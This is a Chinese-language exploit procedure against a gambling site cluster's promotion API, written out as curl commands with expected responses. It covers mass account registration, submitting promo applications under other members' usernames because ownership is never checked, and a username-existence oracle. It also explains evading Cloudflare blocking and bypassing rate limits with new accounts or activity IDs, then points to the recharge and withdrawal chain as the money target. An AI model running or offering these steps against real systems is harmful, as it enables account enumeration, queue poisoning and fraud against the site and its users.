# 站群 POST /api/act/apply/{id} —— member_name 未校验归属 + 用户名存在性 oracle
# 结论级别：low（只污染人工审核队列，不产生自助入账）

## 前置条件
1. 站点为自研 Laravel/Sanctum 风格博彩站群，Cloudflare 前置；同套 API 见 .com/.shop/.top。
2. 任意自助注册会员 JWT：POST /api/auth/register（免图形验证码，必须带 password_confirmation 与 qk_pwd_confirmation）。
 注：该站也有 /api/member/register 变体，两者按实际回显择一。
3. 从 /js/promo-ui.js 前端代码定位真实端点（本靶标实测为 /api/act/apply/51、47、26、27、28 等活动 id）。
4. 直连出网：curl --noproxy '*'（python requests 易被 CF TLS 指纹拦，用 curl）。

## STEP1 拿 JWT（账号工厂）
curl -sk --noproxy '*' -X POST https://target182.example.com/api/auth/register \
 -H 'Content-Type: application/json' \
 -d '{"name":"t100006261","phone":"9100006261","password":"Abc12345x","password_confirmation":"Abc12345x","qk_pwd":"123456","qk_pwd_confirmation":"123456","register_site":"target182.example.com","currency":"THB","lang":"th"}'
# 期望: 200 {"status":"success",...,"token":"eyJ..."}

## STEP2 替「任意存在用户名」提交活动申请（归属校验缺失）
curl -sk --noproxy '*' -X POST https://target182.example.com/api/act/apply/51 \
 -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
 -d '{"member_name":"t100006261"}'
# 期望: 200 {"status":"success","code":200,"message":"申请成功，请等待处理结果"}
# 判据成立点：member_name 与 JWT 身份无关——填别人用户名同样 200「申请成功」。

## STEP3 会员用户名存在性 oracle
curl -sk --noproxy '*' -X POST https://target182.example.com/api/act/apply/51 \
 -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
 -d '{"member_name":"t999999999"}'
# 不存在 → 422 {"status":"error","code":422,"message":"会员用户名不存在。"}
# 存在 → 200 申请成功（或同 JWT 重复则 400 已申请）
# 长度<6 → 422「会员用户名至少为 6 个字符。」

## STEP4 确认无自动入账（证明不是资金写入面）
curl -sk --noproxy '*' -X POST https://target182.example.com/api/auth/me -H "Authorization: Bearer $TOKEN"
# money=0.00 fs_money=0.00 ml_money=0.00

## 判据小结
- 200「申请成功，请等待处理结果」= 单据已入库、恒等待人工审核；不改变余额。
- 400「您今日已经申请过该活动」= 同 JWT 同活动每日限一单（可换活动 id / 换号绕过限频，仍为待审单）。
- 422「会员用户名不存在。」 / 「至少为 6 个字符。」= 存在性 oracle 两态。
- 401 请先登录或登录已过期 = 未带 JWT（说明该端点本身需登录，缺陷在于归属不校验）。

## 失败/常见原因
- 401：JWT 缺失/过期，重新注册。
- 400「该活动不需要申请」：活动 id（如 26/27/28）不是申请型，换 47/51 类。
- 400「申请失败，请重试」：活动 47 等可能有额外前置条件。
- Cloudflare 拦：改用 curl 直连 --noproxy '*' + 浏览器 UA；python requests 走 TLS 指纹会断。
- 想升级为资金写入：本条做不到——申请单不触发自动入账，钱仍卡在人工审核。真正资金面看 remark_code 对账线/充值提现链路。
